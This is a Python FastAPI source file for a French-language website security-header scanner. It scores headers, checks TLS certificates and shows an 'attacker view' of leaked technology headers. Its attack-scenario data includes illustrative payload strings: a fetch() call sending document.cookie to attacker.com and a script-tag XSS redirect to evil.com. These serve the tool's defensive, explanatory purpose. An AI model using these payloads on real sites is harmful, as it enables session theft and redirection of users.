import math
import re
import ssl
import socket
from datetime import datetime, timezone
from urllib.parse import urlparse

from fastapi import FastAPI, Request, Form
from fastapi.responses import HTMLResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
import httpx

app = FastAPI(title="Cyber Dashboard")

app.mount("/static", StaticFiles(directory="static"), name="static")
templates = Jinja2Templates(directory="templates")

GAUGE_CIRCUMFERENCE = round(2 * math.pi * 65, 2)  # r=65 → ≈ 408.41

# ─────────────────────────────────────────────
#  SECURITY HEADERS DEFINITIONS
# ─────────────────────────────────────────────

SECURITY_HEADERS = {
    "Content-Security-Policy": {
        "description": "Définit les sources de contenu autorisées. Protège contre les attaques XSS et l'injection de données malveillantes.",
        "plain_description": "Votre site ne contrôle pas quels scripts peuvent s'exécuter dans le navigateur. Un attaquant peut injecter du code malveillant qui vole des informations ou redirige vos utilisateurs à leur insu.",
        "criticality": "critique",
        "weight": 20,
        "recommendation": "Content-Security-Policy: default-src 'self'",
        "rec_detail": "La directive default-src 'self' restreint le chargement de toutes les ressources (scripts, styles, images) à la même origine, bloquant l'exécution de code injecté depuis des sources externes.",
    },
    "Strict-Transport-Security": {
        "description": "Force le navigateur à utiliser HTTPS exclusivement. Protège contre les attaques de downgrade SSL et le détournement de cookies.",
        "plain_description": "Votre site peut être consulté sans chiffrement. Les données échangées (mots de passe, informations personnelles) peuvent être interceptées par un tiers sur le même réseau.",
        "criticality": "critique",
        "weight": 20,
        "recommendation": "Strict-Transport-Security: max-age=31536000; includeSubDomains",
        "rec_detail": "max-age=31536000 mémorise la règle HTTPS pendant 1 an. includeSubDomains étend la protection à tous les sous-domaines pour éviter les fuites via un sous-domaine non sécurisé.",
    },
    "X-Frame-Options": {
        "description": "Empêche le site d'être embarqué dans un iframe. Protège contre les attaques de clickjacking.",
        "plain_description": "Votre site peut être intégré dans une page piégée à votre insu. Des attaquants peuvent superposer des éléments invisibles pour amener vos utilisateurs à cliquer sur des actions sans le savoir.",
        "criticality": "important",
        "weight": 15,
        "recommendation": "X-Frame-Options: DENY",
        "rec_detail": "DENY bloque tout affichage en iframe, quelle que soit l'origine. Utilisez SAMEORIGIN si vous avez besoin d'iframes internes. Préférez Content-Security-Policy: frame-ancestors pour plus de contrôle.",
    },
    "X-Content-Type-Options": {
        "description": "Empêche le navigateur de deviner le type MIME d'une réponse. Protège contre les attaques de MIME sniffing.",
        "plain_description": "Votre site laisse le navigateur interpréter librement le type des fichiers reçus. Des fichiers malveillants déguisés en images ou documents pourraient être exécutés comme des programmes.",
        "criticality": "important",
        "weight": 15,
        "recommendation": "X-Content-Type-Options: nosniff",
        "rec_detail": "nosniff force le navigateur à respecter le Content-Type déclaré par le serveur, empêchant l'exécution de fichiers malveillants déguisés en images ou texte.",
    },
    "X-XSS-Protection": {
        "description": "Active le filtre XSS intégré des navigateurs legacy. Utile pour Internet Explorer et les anciens Edge.",
        "plain_description": "La protection contre les injections de code n'est pas activée pour les navigateurs anciens. Les utilisateurs sur Internet Explorer ou Edge legacy sont plus vulnérables aux attaques par scripts.",
        "criticality": "recommandé",
        "weight": 10,
        "recommendation": "X-XSS-Protection: 1; mode=block",
        "rec_detail": "mode=block demande au navigateur de bloquer complètement le rendu de la page en cas de détection XSS, plutôt que de tenter de l'assainir. Complémentaire à une bonne CSP.",
    },
    "Referrer-Policy": {
        "description": "Contrôle les informations de référent transmises lors de la navigation. Protège la confidentialité des URLs visitées.",
        "plain_description": "Votre site communique l'adresse des pages visitées aux sites tiers lors des clics. Des URLs contenant des identifiants ou données sensibles pourraient être exposées involontairement.",
        "criticality": "recommandé",
        "weight": 10,
        "recommendation": "Referrer-Policy: strict-origin-when-cross-origin",
        "rec_detail": "Envoie l'origine complète pour les requêtes same-origin, uniquement l'origine (sans chemin ni paramètres) pour les requêtes cross-origin, et rien en cas de downgrade HTTP→HTTPS.",
    },
    "Permissions-Policy": {
        "description": "Contrôle l'accès aux API sensibles du navigateur (caméra, micro, géolocalisation). Réduit la surface d'attaque.",
        "plain_description": "Votre site n'encadre pas l'accès aux fonctionnalités sensibles du navigateur. Des scripts tiers pourraient potentiellement accéder à la caméra, au microphone ou à la localisation de vos visiteurs.",
        "criticality": "recommandé",
        "weight": 10,
        "recommendation": "Permissions-Policy: geolocation=(), microphone=(), camera=()",
        "rec_detail": "La syntaxe () désactive complètement l'API pour toutes les origines. Listez uniquement les APIs nécessaires et accordez les permissions au minimum requis.",
    },
}

# ─────────────────────────────────────────────
#  ATTACKER VIEW — ATTACK SCENARIOS
# ─────────────────────────────────────────────

ATTACK_SCENARIOS = {
    "Content-Security-Policy": {
        "title": "Injection XSS (Cross-Site Scripting)",
        "description": "Sans CSP, il est possible d'injecter des scripts malveillants via les formulaires, paramètres d'URL ou contenu tiers compromis.",
        "example": 'fetch("https://attacker.com/?c="+document.cookie)  →  vol des sessions actives',
        "difficulty": "Facile",
        "impact": "Élevé",
        "diff_css": "diff-easy",
        "impact_css": "impact-high",
    },
    "Strict-Transport-Security": {
        "title": "Man-in-the-Middle (MitM)",
        "description": "Sans HSTS, un attaquant sur le même réseau (Wi-Fi public, café, aéroport) peut intercepter et modifier les échanges en clair.",
        "example": "SSLstrip : l'attaquant force la connexion en HTTP et lit les identifiants en clair au passage.",
        "difficulty": "Moyen",
        "impact": "Élevé",
        "diff_css": "diff-medium",
        "impact_css": "impact-high",
    },
    "X-Frame-Options": {
        "title": "Clickjacking",
        "description": "Le site peut être chargé dans une iframe invisible superposée à une page piège. L'utilisateur croit agir sur la page visible mais interagit avec votre site.",
        "example": "Bouton 'Confirmer le virement' masqué sous 'Participer au jeu' → l'utilisateur valide une action sans le savoir.",
        "difficulty": "Facile",
        "impact": "Moyen",
        "diff_css": "diff-easy",
        "impact_css": "impact-medium",
    },
    "X-Content-Type-Options": {
        "title": "MIME Sniffing — Exécution de fichiers déguisés",
        "description": "Le navigateur peut réinterpréter le type d'un fichier uploadé. Un fichier malveillant déguisé en image peut être exécuté comme script.",
        "example": "Upload de 'photo.jpg' contenant du JS → navigateur détecte le vrai type → exécution du script.",
        "difficulty": "Moyen",
        "impact": "Moyen",
        "diff_css": "diff-medium",
        "impact_css": "impact-medium",
    },
    "X-XSS-Protection": {
        "title": "XSS Réfléchi sur navigateurs legacy",
        "description": "Les utilisateurs sur IE ou anciens Edge d'entreprise ne bénéficient d'aucun filtre XSS natif.",
        "example": "/search?q=<script>document.location='https://evil.com'</script>  →  redirect silencieuse.",
        "difficulty": "Facile",
        "impact": "Faible",
        "diff_css": "diff-easy",
        "impact_css": "impact-low",
    },
    "Referrer-Policy": {
        "title": "Fuite de tokens via l'en-tête Referer",
        "description": "Les URLs complètes (avec tokens de reset, IDs privés, paramètres sensibles) sont transmises aux services tiers lors des clics.",
        "example": "/reset-password?token=abc123  →  exposé à Google Analytics ou un partenaire publicitaire.",
        "difficulty": "Facile",
        "impact": "Faible",
        "diff_css": "diff-easy",
        "impact_css": "impact-low",
    },
    "Permissions-Policy": {
        "title": "Abus des API navigateur par scripts tiers",
        "description": "Des scripts tiers présents sur la page (analytics, publicités, widgets) peuvent accéder aux API sensibles sans restriction.",
        "example": "Script publicitaire compromis → demande géolocalisation en arrière-plan → exfiltration des coordonnées GPS.",
        "difficulty": "Moyen",
        "impact": "Moyen",
        "diff_css": "diff-medium",
        "impact_css": "impact-medium",
    },
}

# ─────────────────────────────────────────────
#  ATTACKER VIEW — SENSITIVE HEADERS
# ─────────────────────────────────────────────

SENSITIVE_HEADER_RULES = {
    "x-powered-by": {
        "label": "Stack technique exposée",
        "deduction": lambda v: f"'{v}' révèle le langage ou framework. L'attaquant peut lancer des scans automatisés de CVE et chercher des exploits sur Exploit-DB.",
        "severity": "high",
    },
    "x-aspnet-version": {
        "label": "Version ASP.NET exposée",
        "deduction": lambda v: f"Version exacte '{v}' identifiée. Les CVE spécifiques à cette version sont référencées dans le NVD (National Vulnerability Database).",
        "severity": "high",
    },
    "x-aspnetmvc-version": {
        "label": "Version ASP.NET MVC exposée",
        "deduction": lambda v: f"'{v}' permet de cibler des exploits spécifiques au framework MVC.",
        "severity": "high",
    },
    "x-runtime": {
        "label": "Temps d'exécution Ruby on Rails",
        "deduction": lambda v: f"Temps de traitement '{v}s' visible. Exploitable pour des attaques de timing (énumération d'utilisateurs, Oracle de chiffrement).",
        "severity": "medium",
    },
    "x-generator": {
        "label": "CMS / générateur exposé",
        "deduction": lambda v: f"'{v}' révèle le CMS utilisé. L'attaquant peut cibler les vulnérabilités connues de ce CMS (plugins, thèmes, core).",
        "severity": "medium",
    },
    "x-debug-token": {
        "label": "Token de débogage en production",
        "deduction": lambda v: "Token Symfony Profiler actif ! Accès possible aux traces d'exécution, requêtes SQL, variables d'environnement et logs.",
        "severity": "critical",
    },
    "x-debug-token-link": {
        "label": "Lien Symfony Profiler exposé",
        "deduction": lambda v: f"Lien direct vers l'interface de debug : '{v}'. Fuite potentielle de toute la configuration de l'application.",
        "severity": "critical",
    },
    "x-drupal-cache": {
        "label": "CMS Drupal détecté",
        "deduction": lambda v: "Drupal identifié. Vulnérabilités critiques connues (Drupalgeddon 2 & 3, SA-CORE-2018-002). L'attaquant cherche la version exacte.",
        "severity": "high",
    },
}


# ─────────────────────────────────────────────
#  SCORING & DISPLAY HELPERS
# ─────────────────────────────────────────────

def get_grade(score: int) -> dict:
    if score >= 85:
        return {"letter": "A", "color": "#00ff88", "label": "Excellent"}
    if score >= 70:
        return {"letter": "B", "color": "#66dd99", "label": "Bon"}
    if score >= 50:
        return {"letter": "C", "color": "#ffaa00", "label": "Moyen"}
    if score >= 30:
        return {"letter": "D", "color": "#ff7733", "label": "Insuffisant"}
    return {"letter": "F", "color": "#ff4444", "label": "Critique"}


def get_executive_summary(score: int) -> list[str]:
    if score <= 30:
        return [
            "Votre site ne dispose d'aucune protection standard contre les attaques web courantes.",
            "Des données sensibles pourraient être interceptées, manipulées ou volées par des tiers malveillants.",
            "Une mise en conformité est fortement recommandée dans les meilleurs délais.",
        ]
    if score <= 60:
        return [
            "Votre site dispose de protections partielles, mais des failles importantes subsistent.",
            "Des améliorations ciblées permettraient de réduire significativement le risque d'incidents.",
            "Il est recommandé de traiter les points critiques en priorité.",
        ]
    return [
        "Votre site applique les bonnes pratiques de sécurité web.",
        "Les protections en place réduisent efficacement les risques d'attaques courantes.",
        "Continuez à surveiller et maintenir ces configurations pour rester protégé.",
    ]


def get_risk_level(score: int) -> dict:
    if score <= 30:
        return {"icon": "🔴", "label": "Risque critique", "detail": "Action immédiate requise", "css": "risk-critical"}
    if score <= 60:
        return {"icon": "🟠", "label": "Risque modéré", "detail": "Améliorations recommandées", "css": "risk-moderate"}
    return {"icon": "🟢", "label": "Bien protégé", "detail": "Maintenir la vigilance", "css": "risk-good"}


def get_attack_score_info(atk_score: int) -> dict:
    if atk_score >= 70:
        return {"label": "Surface d'attaque élevée", "color": "#ff3333", "css": "atk-high"}
    if atk_score >= 40:
        return {"label": "Surface d'attaque modérée", "color": "#ff8800", "css": "atk-medium"}
    return {"label": "Faible surface d'attaque", "color": "#ffcc00", "css": "atk-low"}


# ─────────────────────────────────────────────
#  ATTACKER VIEW ANALYSIS
# ─────────────────────────────────────────────

def analyze_technologies(headers_lower: dict) -> list[dict]:
    techs = []

    # Web server
    server = headers_lower.get("server", "")
    if server:
        has_version = bool(re.search(r"[\d.]{3,}", server))
        techs.append({
            "category": "Serveur web",
            "header": "Server",
            "value": server,
            "risk": (
                f"Version précise identifiée : '{server}'. L'attaquant peut interroger directement NVD/Exploit-DB pour cette version."
                if has_version else
                f"Serveur '{server}' identifié. Des outils comme Nikto ou Nuclei vont cibler les vulnérabilités connues de ce serveur."
            ),
            "severity": "high" if has_version else "medium",
        })

    # Framework / language
    powered_by = headers_lower.get("x-powered-by", "")
    if powered_by:
        techs.append({
            "category": "Langage / Framework",
            "header": "X-Powered-By",
            "value": powered_by,
            "risk": f"Stack applicatif exposé : '{powered_by}'. Recherche de CVE et d'exploits publics possible immédiatement.",
            "severity": "high",
        })

    # ASP.NET version
    aspnet = headers_lower.get("x-aspnet-version", "")
    if aspnet:
        techs.append({
            "category": "Framework .NET",
            "header": "X-AspNet-Version",
            "value": f"ASP.NET {aspnet}",
            "risk": f"Version ASP.NET '{aspnet}' identifiée. Vulnérabilités documentées accessibles via le NVD.",
            "severity": "high",
        })

    # Ruby on Rails
    if "x-runtime" in headers_lower:
        techs.append({
            "category": "Framework",
            "header": "X-Runtime",
            "value": f"Ruby on Rails ({headers_lower['x-runtime']}s)",
            "risk": "Ruby on Rails identifié via X-Runtime. Le temps d'exécution est exploitable pour des attaques de timing.",
            "severity": "medium",
        })

    # Cloudflare
    if "cf-ray" in headers_lower:
        techs.append({
            "category": "CDN / WAF",
            "header": "CF-Ray",
            "value": f"Cloudflare ({headers_lower['cf-ray']})",
            "risk": "Cloudflare détecté. L'attaquant va tenter de découvrir l'IP d'origine (via historique DNS, certificats CT logs, mail headers) pour contourner le WAF.",
            "severity": "low",
        })

    # CloudFront (AWS)
    elif "x-amz-cf-id" in headers_lower:
        techs.append({
            "category": "CDN",
            "header": "X-Amz-Cf-Id",
            "value": "Amazon CloudFront",
            "risk": "CloudFront (AWS) identifié. L'attaquant peut tenter de trouver l'IP du bucket S3 ou de l'origine pour attaquer directement.",
            "severity": "medium",
        })

    # Fastly
    elif "x-fastly-request-id" in headers_lower or "fastly-restarts" in headers_lower:
        key = "x-fastly-request-id" if "x-fastly-request-id" in headers_lower else "fastly-restarts"
        techs.append({
            "category": "CDN",
            "header": key,
            "value": "Fastly",
            "risk": "Fastly CDN identifié. Recherche possible de l'IP d'origine pour attaque directe.",
            "severity": "low",
        })

    # Varnish
    if "x-varnish" in headers_lower:
        techs.append({
            "category": "Cache",
            "header": "X-Varnish",
            "value": f"Varnish Cache ({headers_lower['x-varnish']})",
            "risk": "Varnish Cache détecté. Des techniques de cache poisoning peuvent être explorées pour injecter du contenu malveillant dans le cache.",
            "severity": "medium",
        })

    # Generic CDN/cache via X-Cache
    elif "x-cache" in headers_lower and "cf-ray" not in headers_lower:
        techs.append({
            "category": "CDN / Cache",
            "header": "X-Cache",
            "value": headers_lower["x-cache"],
            "risk": "Système de cache détecté. Attaques de cache poisoning ou d'énumération de contenu cachés possibles.",
            "severity": "low",
        })

    # Via proxy
    via = headers_lower.get("via", "")
    if via:
        techs.append({
            "category": "Proxy intermédiaire",
            "header": "Via",
            "value": via,
            "risk": f"Proxies intermédiaires identifiés : '{via}'. Révèle l'infrastructure interne et les versions des équipements réseau.",
            "severity": "low",
        })

    # Drupal CMS
    if "x-drupal-cache" in headers_lower or "x-drupal-dynamic-cache" in headers_lower:
        key = "x-drupal-cache" if "x-drupal-cache" in headers_lower else "x-drupal-dynamic-cache"
        techs.append({
            "category": "CMS",
            "header": key,
            "value": "Drupal",
            "risk": "Drupal identifié. Vulnérabilités critiques connues (Drupalgeddon 2/3). L'attaquant cherche maintenant la version exacte via /CHANGELOG.txt.",
            "severity": "high",
        })

    return techs


def analyze_exposed_info(headers_lower: dict) -> list[dict]:
    exposed = []

    # Server with version number
    server = headers_lower.get("server", "")
    if server and re.search(r"[\d.]{3,}", server):
        exposed.append({
            "header": "Server",
            "value": server,
            "label": "Version du serveur web exposée",
            "deduction": f"'{server}' → recherche immédiate sur searchsploit, Exploit-DB, Shodan. Chaque version a ses CVE documentées.",
            "severity": "high",
        })

    # Check known sensitive headers
    for header_name, rule in SENSITIVE_HEADER_RULES.items():
        value = headers_lower.get(header_name)
        if value:
            exposed.append({
                "header": header_name,
                "value": value,
                "label": rule["label"],
                "deduction": rule["deduction"](value),
                "severity": rule["severity"],
            })

    # Any x-debug-* headers not already covered
    for h_name, h_val in headers_lower.items():
        if h_name.startswith("x-debug") and h_name not in SENSITIVE_HEADER_RULES:
            exposed.append({
                "header": h_name,
                "value": h_val,
                "label": "Header de débogage détecté",
                "deduction": f"Header '{h_name}' présent en production. Indique une configuration de développement non nettoyée. Peut révéler des informations internes.",
                "severity": "critical",
            })

    return exposed


def generate_attack_scenarios(results: list) -> list[dict]:
    scenarios = []
    for h in results:
        if not h["present"] and h["name"] in ATTACK_SCENARIOS:
            s = ATTACK_SCENARIOS[h["name"]].copy()
            s["missing_header"] = h["name"]
            scenarios.append(s)
    return scenarios


# ─────────────────────────────────────────────
#  SSL / TLS
# ─────────────────────────────────────────────

def get_ssl_info(hostname: str) -> dict:
    ctx = ssl.create_default_context()
    try:
        with socket.create_connection((hostname, 443), timeout=10) as sock:
            with ctx.wrap_socket(sock, server_hostname=hostname) as tls:
                cert = tls.getpeercert()
                tls_version = tls.version()

        expires_str = cert.get("notAfter", "")
        expires_dt = datetime.strptime(expires_str, "%b %d %H:%M:%S %Y %Z").replace(tzinfo=timezone.utc)
        days_remaining = (expires_dt - datetime.now(timezone.utc)).days
        issuer = dict(x[0] for x in cert.get("issuer", []))
        subject = dict(x[0] for x in cert.get("subject", []))

        return {
            "valid": True,
            "issuer": issuer.get("organizationName", issuer.get("commonName", "Inconnu")),
            "common_name": subject.get("commonName", hostname),
            "expires": expires_dt.strftime("%d/%m/%Y"),
            "days_remaining": days_remaining,
            "tls_version": tls_version,
            "expiry_warning": days_remaining < 30,
        }
    except ssl.SSLCertVerificationError as e:
        return {"valid": False, "error": f"Certificat invalide : {e}"}
    except ConnectionRefusedError:
        return {"valid": False, "error": "Port 443 fermé — HTTPS non disponible."}
    except Exception as e:
        return {"valid": False, "error": f"Impossible d'analyser le certificat : {e}"}


# ─────────────────────────────────────────────
#  ROUTES
# ─────────────────────────────────────────────

@app.get("/", response_class=HTMLResponse)
async def home(request: Request):
    return templates.TemplateResponse("index.html", {"request": request})


@app.post("/scan", response_class=HTMLResponse)
async def scan(request: Request, url: str = Form(...)):
    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    hostname = urlparse(url).hostname
    error = None
    results = []
    score = 0
    response_url = url
    ssl_info = None
    headers_lower = {}

    try:
        async with httpx.AsyncClient(follow_redirects=True, timeout=10.0) as client:
            resp = await client.get(
                url, headers={"User-Agent": "CyberDashboard/1.0 SecurityHeaderScanner"}
            )
            response_url = str(resp.url)
            headers_lower = {k.lower(): v for k, v in resp.headers.items()}

        for header_name, meta in SECURITY_HEADERS.items():
            value = headers_lower.get(header_name.lower())
            present = value is not None
            if present:
                score += meta["weight"]
            results.append({
                "name": header_name,
                "present": present,
                "value": value,
                "description": meta["description"],
                "plain_description": meta["plain_description"],
                "criticality": meta["criticality"],
                "weight": meta["weight"],
                "recommendation": meta["recommendation"],
                "rec_detail": meta["rec_detail"],
            })

        if hostname and response_url.startswith("https://"):
            ssl_info = get_ssl_info(hostname)

    except httpx.TimeoutException:
        error = f"Délai d'attente dépassé lors de la connexion à {url}"
    except httpx.RequestError as e:
        error = f"Impossible de joindre {url} : {e}"

    # Defender view data
    grade = get_grade(score)
    gauge_offset = round(GAUGE_CIRCUMFERENCE * (1 - score / 100), 2)

    # Attacker view data
    attack_score = 100 - score
    atk_info = get_attack_score_info(attack_score)
    atk_gauge_offset = round(GAUGE_CIRCUMFERENCE * (1 - attack_score / 100), 2)
    technologies = analyze_technologies(headers_lower)
    exposed_info = analyze_exposed_info(headers_lower)
    attack_scenarios = generate_attack_scenarios(results)

    return templates.TemplateResponse("results.html", {
        "request": request,
        "url": response_url,
        "results": results,
        "score": score,
        "ssl_info": ssl_info,
        "error": error,
        # defender
        "grade": grade,
        "gauge_offset": gauge_offset,
        "gauge_circumference": GAUGE_CIRCUMFERENCE,
        "summary": get_executive_summary(score),
        "risk": get_risk_level(score),
        # attacker
        "attack_score": attack_score,
        "atk_info": atk_info,
        "atk_gauge_offset": atk_gauge_offset,
        "technologies": technologies,
        "exposed_info": exposed_info,
        "attack_scenarios": attack_scenarios,
    })
